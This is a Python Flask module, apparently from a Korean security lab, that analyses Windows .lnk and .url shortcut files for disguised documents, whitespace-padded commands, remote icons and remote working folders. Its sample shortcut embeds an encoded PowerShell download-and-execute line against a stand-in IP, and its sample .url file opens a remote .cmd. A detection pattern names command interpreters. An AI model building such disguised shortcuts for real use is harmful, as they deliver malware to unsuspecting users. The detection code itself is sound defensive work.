"""바로가기 살펴보기: 윈도우 바로가기(.lnk)와 인터넷 바로가기(.url)를 열면 실제로 무엇이 실행되는지 보여 준다.

바로가기를 열거나 적힌 주소에 접속하지 않는다. 명령은 '수상한 명령 살펴보기'와 같은 규칙으로 읽는다. 넣은 파일은 저장하지 않는다.
"""

import base64
import binascii
import ipaddress
import re
import struct
from dataclasses import dataclass, field

from flask import render_template, request

from lab.command_tool import covered, look_command
from lab.lnk_read import MAGIC, Link, read_link
from lab.pcap_base import SEVERITY_ORDER, clean
from lab.ssh_tool import Finding

HIGH, MIDDLE, LOW = "높음", "중간", "낮음"
MAX_FILE = 30_000_000
RUNNER = re.compile(r"(?i)(?:^|[\\/])(cmd|powershell|pwsh|mshta|wscript|cscript|rundll32|regsvr32|msiexec|certutil|bitsadmin|forfiles|conhost|wmic|schtasks|msbuild|installutil|python\w?|curl|ssh|scp|pcalua|bash|wsl)(?:\.exe)?\"?$")
PAPER = r"(?:pdf|docx?|docm|xlsx?|xlsm|pptx?|hwpx?|txt|rtf|csv|jpe?g|png|gif|bmp|zip|mp4|html?)"
PAPER_ICON = re.compile(rf"(?i)\.{PAPER}$|(?:^|[\\/])(?:winword|excel|powerpnt|acrord32|acrobat|foxit\w*|hwp|hword|wordpad|notepad|msedge|chrome|firefox|sumatrapdf|photoviewer)(?:\.exe|\.dll)?$")
PAPER_NAME = re.compile(rf"(?i)\.{PAPER}(?:\.lnk)?$")
BLANK = re.compile(r"[ \t\r\n\v\f\u00a0\u2000-\u200b\u3000]{30,}")
REMOTE = re.compile(r"(?i)^(?:file:/{0,5}|\\\\\?\\unc\\|\\\\|//)(?![a-z]:|/|\\|\?)([^\\/@:]{1,253})")
WINDOWS = {0: "안 보이게", 1: "보통 창", 3: "꽉 찬 창", 7: "작업 표시줄에 접어서"}
KINDS = ((b"MZ", "실행 파일"), (b"%PDF", "PDF"), (b"PK\x03\x04", "ZIP이나 오피스 문서"), (b"\xd0\xcf\x11\xe0", "옛 오피스 문서"), (b"\xff\xd8\xff", "JPG 그림"), (b"\x89PNG", "PNG 그림"), (b"MSCF", "CAB 압축"), (b"<", "HTML이나 스크립트"))
STOP = "열지 말고 지웁니다. 메일이나 압축으로 받은 바로가기는 문서가 아닙니다. 이미 열었다면 그 컴퓨터의 네트워크를 끊고 담당자에게 알립니다."


@dataclass
class Looked:
    kind: str
    runs: str  # 열면 실행되는 것
    parts: list
    findings: list = field(default_factory=list)
    layers: list = field(default_factory=list)
    links: list = field(default_factory=list)
    notes: list = field(default_factory=list)


def spaced(text, limit=600):
    """긴 빈칸은 개수로 바꾸고 비밀 값을 가린다."""
    text = BLANK.sub(lambda m: f" …빈칸 {len(m[0]):,}개… ", text)
    return clean(covered(text), limit)


def is_inside(host):
    """사내망의 이름이나 주소인가."""
    try:
        address = ipaddress.ip_address(host.strip("[]"))
        return address.is_private and host not in ("192.0.2.1",) and not any(address in net for net in map(ipaddress.ip_network, ("192.0.2.0/24", "198.51.100.0/24", "203.0.113.0/24")) if address.version == 4)
    except ValueError:
        return "." not in host or host.lower().endswith((".local", ".lan", ".internal", ".corp"))


def look_remote(looked, value, what):
    m = REMOTE.match(value.strip())
    if not m:
        return
    inside = is_inside(m[1])
    if what == "그림":
        looked.findings.append(Finding(MIDDLE if inside else HIGH, "그림을 다른 컴퓨터에서 가져옴", [spaced(value, 300)], "바로가기를 누르지 않고 **폴더를 열어 보기만 해도** 윈도우가 그림을 가지러 그 컴퓨터에 접속합니다. 그때 내 윈도우 계정의 이름과 비밀번호로 셈한 값(NTLM)이 함께 갑니다.", "지웁니다. 방화벽에서 바깥으로 나가는 445번 포트를 막으면 그 값이 인터넷으로 새지 않습니다.", ""))
    elif not inside:
        looked.findings.append(Finding(HIGH, "인터넷에 있는 다른 컴퓨터의 파일을 실행함", [f"{what}: {spaced(value, 300)}"], "내려받는 것이 보이지 않는데, 그 컴퓨터의 공유 폴더에 있는 파일이 바로 실행됩니다. 그 파일은 언제든 바뀔 수 있습니다.", STOP, ""))
    else:
        looked.findings.append(Finding(LOW, "사내망의 다른 컴퓨터에 있는 것을 엶", [f"{what}: {spaced(value, 300)}"], "회사의 공유 폴더라면 흔한 모양입니다. 그 폴더에 아무나 쓸 수 있으면 파일이 바뀌어도 모릅니다.", "컴퓨터의 이름이 아는 것인지 확인합니다.", ""))


def last(path):
    return re.split(r"[\\/]", path.rstrip("\\/"))[-1].lower()


def target_of(link: Link) -> str:
    whole = link.items if re.match(r"[A-Za-z]:\\|\\\\|\w{2,20}:", link.items) else ""
    return link.env or whole or link.target or link.items or link.relative


def look_link(data: bytes, name: str = "") -> Looked:
    link = read_link(data)
    target, args = target_of(link), link.args
    runner = RUNNER.search(target)
    looked = Looked("윈도우 바로가기(.lnk)", spaced(f"{target} {args}".strip(), 1500) or "(가리키는 것이 적혀 있지 않습니다)", [])
    icon = link.icon_env or link.icon
    for title, value in (("파일의 이름", name), ("가리키는 것", target), ("함께 넘기는 글", args), ("시작 폴더", link.folder), ("설명", link.name), ("그림", f"{icon} ({link.icon_number}번)" if icon else ""),
                         ("창", WINDOWS.get(link.window, "보통 창")), ("바로 가기 키", hot_key(link.key)), ("원본이 있던 곳", " ".join(x for x in (link.drive, link.label) if x)), ("원본의 크기", f"{link.size:,}바이트" if link.size else ""),
                         *(("원본을 " + k, v) for k, v in link.times.items()), ("만든 컴퓨터", " / ".join(x for x in (link.machine, link.mac) if x))):
        if value:
            looked.parts.append((title, spaced(value)))
    disguise = [x for x in (f"그림: {spaced(icon, 200)}" if PAPER_ICON.search(icon) else "", f"이름: {clean(name, 200)}" if PAPER_NAME.search(name) else "", f"설명: {spaced(link.name, 200)}" if PAPER_NAME.search(link.name) else "") if x]
    if runner and args.strip():
        command = look_command(f"{runner[1]} {BLANK.sub(' ', args).strip()}")
        worst = command.issues[0].severity if command.issues else ""
        looked.layers, looked.links, looked.notes = command.layers, command.links, command.notes
        if disguise:
            looked.findings.append(Finding(HIGH, "문서인 척하지만 명령을 실행하는 바로가기", disguise + [f"실행: {spaced(target + ' ' + args, 300)}"], "그림과 이름은 만든 사람이 마음대로 고를 수 있고, 윈도우는 `.lnk`라는 꼬리를 **늘 숨깁니다**. 그래서 문서로 보이지만, 열면 위의 명령이 실행됩니다. 진짜 문서를 함께 띄워 눈치채지 못하게 하기도 합니다.", STOP, ""))
        elif worst != HIGH:
            looked.findings.append(Finding(MIDDLE, "명령을 실행하는 바로가기", [spaced(target + " " + args, 300)] + ([f"창: {WINDOWS[7]}"] if link.window == 7 else []), "직접 만든 업무용 바로가기에도 있는 모양입니다. 받은 것이라면 명령이 무엇을 하는지 먼저 읽어 보세요.", "만든 사람을 모르면 열지 않습니다.", ""))
        for issue in command.issues:
            looked.findings.append(Finding(issue.severity, "명령: " + issue.title, [spaced(issue.source, 300)] if issue.source else [], issue.why, STOP if issue.severity == HIGH else "이 부분이 왜 있는지 만든 사람에게 묻습니다.", ""))
    gap = BLANK.search(args)
    if gap and args[gap.end():].strip():
        looked.findings.append(Finding(HIGH, "명령을 빈칸으로 밀어 숨김", [spaced(args, 300)], "속성 창의 '대상' 칸은 좁아서, 앞을 빈칸이나 줄바꿈으로 채우면 진짜 명령이 보이지 않습니다. 2025년에 CVE-2025-9491이라는 번호가 붙은 방법입니다.", "속성 창만 보고 판단하지 않습니다. " + STOP, ""))
    elif len(target) + len(args) > 260 and runner:
        looked.findings.append(Finding(MIDDLE, "속성 창에 다 보이지 않을 만큼 긴 명령", [f"{len(args):,}자"], "속성 창의 '대상' 칸은 오랫동안 앞의 260자까지만 보여 주었습니다. 뒤쪽에 무엇이 있는지 이 화면에서 확인하세요.", "만든 사람을 모르면 열지 않습니다.", ""))
    look_remote(looked, target, "가리키는 것")
    look_remote(looked, icon, "그림")
    if link.items and link.target and last(link.items) != last(link.target) and re.search(r"\.\w{2,4}$", last(link.items)) and re.search(r"\.\w{2,4}$", last(link.target)):
        looked.findings.append(Finding(MIDDLE, "두 곳에 적힌 대상이 다름", [f"번호표: {spaced(link.items, 200)}", f"자리 정보: {spaced(link.target, 200)}"], "바로가기에는 가리키는 것이 두 번 적히고, 윈도우는 번호표를 먼저 씁니다. 다르게 적으면 검사하는 프로그램을 속일 수 있습니다. 파일의 이름이 바뀐 뒤에 남은 것일 수도 있습니다.", "번호표에 적힌 것을 진짜로 봅니다.", ""))
    if len(link.extra.strip(b"\0")) > 64:
        kind = next((title for mark, title in KINDS if link.extra.lstrip(b"\0\r\n ").startswith(mark)), "알 수 없는 자료")
        looked.findings.append(Finding(HIGH if runner else MIDDLE, "바로가기 뒤에 다른 것이 붙어 있음", [f"{len(link.extra):,}바이트, 앞부분은 {kind}"], "바로가기는 보통 몇 킬로바이트입니다. 뒤에 붙인 문서나 프로그램을 명령이 잘라 내어 여는 방법이 있습니다. 내려받는 흔적이 남지 않습니다.", STOP, ""))
    if link.machine and not runner:
        looked.findings.append(Finding(LOW, "만든 컴퓨터의 이름이 적혀 있음", [f"컴퓨터: {clean(link.machine, 60)}"] + ([f"랜카드의 주소: {link.mac}"] if link.mac else []), "바로가기를 남에게 주면 컴퓨터의 이름과 폴더, 때로는 사용자의 이름까지 함께 갑니다. 사고를 조사할 때는 거꾸로 만든 사람을 찾는 단서가 됩니다.", "바깥에 줄 때는 바로가기 대신 진짜 파일을 줍니다.", ""))
    looked.findings.sort(key=lambda f: SEVERITY_ORDER.index(f.severity))
    return looked


def hot_key(number):
    key, more = number & 0xFF, number >> 8
    if not key:
        return ""
    name = chr(key) if 0x30 <= key <= 0x5A else f"F{key - 0x6F}" if 0x70 <= key <= 0x87 else f"{key:#x}"
    return " + ".join([w for bit, w in ((2, "Ctrl"), (4, "Alt"), (1, "Shift")) if more & bit] + [name])


def is_url_file(text: str) -> bool:
    return bool(re.search(r"(?im)^\s{0,20}\[InternetShortcut(?:\.[AW])?\][ \t]*$", text[:3000]))


def look_url(text: str, name: str = "") -> Looked:
    cells = {}
    for line in text[:200_000].splitlines():
        key, sign, value = line.partition("=")
        if sign:
            cells.setdefault(key.strip().lower(), value.strip().strip('"'))
    url, icon, folder = cells.get("url", ""), cells.get("iconfile", ""), cells.get("workingdirectory", "")
    looked = Looked("인터넷 바로가기(.url)", spaced(url, 1500) or "(주소가 적혀 있지 않습니다)", [])
    for title, value in (("파일의 이름", name), ("여는 주소", url), ("그림", f"{icon} ({cells.get('iconindex', '0')}번)" if icon else ""), ("시작 폴더", folder)):
        if value:
            looked.parts.append((title, spaced(value)))
    look_remote(looked, url, "여는 주소")
    look_remote(looked, icon, "그림")
    scheme = re.match(r"(?i)([a-z][a-z0-9+.-]{1,40}):", url)
    if m := REMOTE.match(folder):
        looked.findings.append(Finding(MIDDLE if is_inside(m[1]) else HIGH, "시작 폴더가 다른 컴퓨터에 있음", [f"여는 것: {spaced(url, 200)}", f"시작 폴더: {spaced(folder, 200)}"], "윈도우에 원래 있는 프로그램을 가리키지만, 그 프로그램이 함께 부르는 파일을 시작 폴더에서 먼저 찾습니다. 그래서 남의 컴퓨터에 있는 가짜 파일이 실행됩니다(CVE-2025-33053에 쓰인 방법).", STOP, ""))
    if scheme and scheme[1].lower() == "file" and not REMOTE.match(url):
        runs = re.search(r"(?i)\.(?:exe|cmd|bat|vbs|js|hta|lnk|url|msi|ps1|cpl|scr)\b", url)
        looked.findings.append(Finding(MIDDLE if runs else LOW, "웹 주소가 아니라 이 컴퓨터의 파일을 엶", [spaced(url, 300)], "인터넷 바로가기로 보이지만 파일이나 프로그램을 엽니다.", "만든 사람을 모르면 열지 않습니다.", ""))
    elif scheme and scheme[1].lower() not in ("http", "https", "file", "mailto", "steam", "ftp"):
        looked.findings.append(Finding(MIDDLE, "웹 주소가 아니라 다른 앱을 부름", [spaced(url, 300)], "주소의 앞부분이 어느 앱을 켤지 정합니다. `search-ms:`나 `ms-msdt:`처럼 윈도우의 기능을 부르는 주소가 공격에 쓰인 일이 있습니다.", "앞부분이 어떤 앱의 것인지 확인하고, 모르면 열지 않습니다.", ""))
    if url and PAPER_NAME.search(re.sub(r"(?i)\.url$", "", name)):
        looked.findings.append(Finding(MIDDLE, "문서처럼 지은 이름", [clean(name, 200)], "윈도우는 `.url`이라는 꼬리를 숨기므로 문서로 보입니다. 열면 위의 주소로 갑니다.", STOP, ""))
    looked.findings.sort(key=lambda f: SEVERITY_ORDER.index(f.severity))
    return looked


def make_link(target, args="", icon="", name="", icon_number=0, window=1, extra=b"") -> bytes:
    """연습용 바로가기. 시각과 컴퓨터 이름은 적지 않는다."""
    flags = 0x80 | 0x200 | (4 if name else 0) | (0x20 if args else 0) | (0x40 if icon else 0)
    out = MAGIC + struct.pack("<II24xIiIH10x", flags, 0x20, 0, icon_number, window, 0)
    for value in (name, args, icon):
        if value:
            out += struct.pack("<H", len(value)) + value.encode("utf-16-le")
    block = target.encode("latin-1").ljust(260, b"\0") + target.encode("utf-16-le").ljust(520, b"\0")
    return out + struct.pack("<II", 788, 0xA0000001) + block + bytes(4) + extra


def sample_link() -> bytes:
    page = base64.b64encode("iwr http://203.0.113.80/v/a.txt | iex".encode("utf-16-le")).decode()
    return make_link("%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", " " * 300 + f"-w hidden -enc {page}", "C:\\Program Files\\Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe", "PDF 문서", window=7)


SAMPLE_URL = """\
[InternetShortcut]
URL=file://203.0.113.80@80/docs/invoice.cmd
IconFile=C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe
IconIndex=11
"""


def from_base64(text: str):
    """붙여 넣은 base64가 바로가기면 그 바이트."""
    word = re.sub(r"-----[A-Z ]{3,40}-----|\s", "", text[:4_000_000])
    if not word.startswith("TAAAAAEUAgAAAAAAwAAAAAAAAE"):
        return None
    word = re.match(r"[A-Za-z0-9+/]*", word)[0]
    try:
        return base64.b64decode(word[:len(word) // 4 * 4 if len(word) % 4 == 1 else None] + "=" * (-len(word) % 4 if len(word) % 4 != 1 else 0))
    except (binascii.Error, ValueError):
        return None


def is_shortcut_text(text: str) -> bool:
    return is_url_file(text) or text.lstrip().startswith("TAAAAAEUAgAAAAAAwAAAAAAAAE")


def look_text(text: str) -> Looked:
    if data := from_base64(text):
        return look_link(data)
    if is_url_file(text):
        return look_url(text)
    raise ValueError("바로가기로 보이지 않습니다. .lnk나 .url 파일을 고르거나, .url 파일의 글이나 .lnk를 base64로 바꾼 글을 붙여 넣어 주세요.")


def look_file(name: str, data: bytes) -> Looked:
    if data.startswith(MAGIC[:4]):
        return look_link(data[:MAX_FILE], name)
    text = data[:4_000_000].decode("utf-16" if data[:2] in (b"\xff\xfe", b"\xfe\xff") else "utf-8-sig", "replace")
    return look_url(text, name) if is_url_file(text) else look_text(text)


def register(app):
    @app.route("/tools/shortcut", methods=["GET", "POST"])
    def lnk_tool():
        looked, error = None, None
        if request.method == "POST":
            sample, upload = request.form.get("sample", ""), request.files.get("file")
            try:
                if sample == "lnk":
                    looked = look_link(sample_link(), "견적서_0402.pdf.lnk")
                elif sample == "url":
                    looked = look_url(SAMPLE_URL, "청구서.url")
                elif upload and upload.filename:
                    looked = look_file(upload.filename, upload.read())
                else:
                    text = request.form.get("text", "")
                    if not text.strip():
                        raise ValueError("바로가기 파일을 고르거나 글을 붙여 넣어 주세요. 탐색기에서는 .lnk 꼬리가 보이지 않습니다.")
                    looked = look_text(text)
            except ValueError as exc:
                error = str(exc)
        return render_template("lnk_tool.html", looked=looked, error=error)
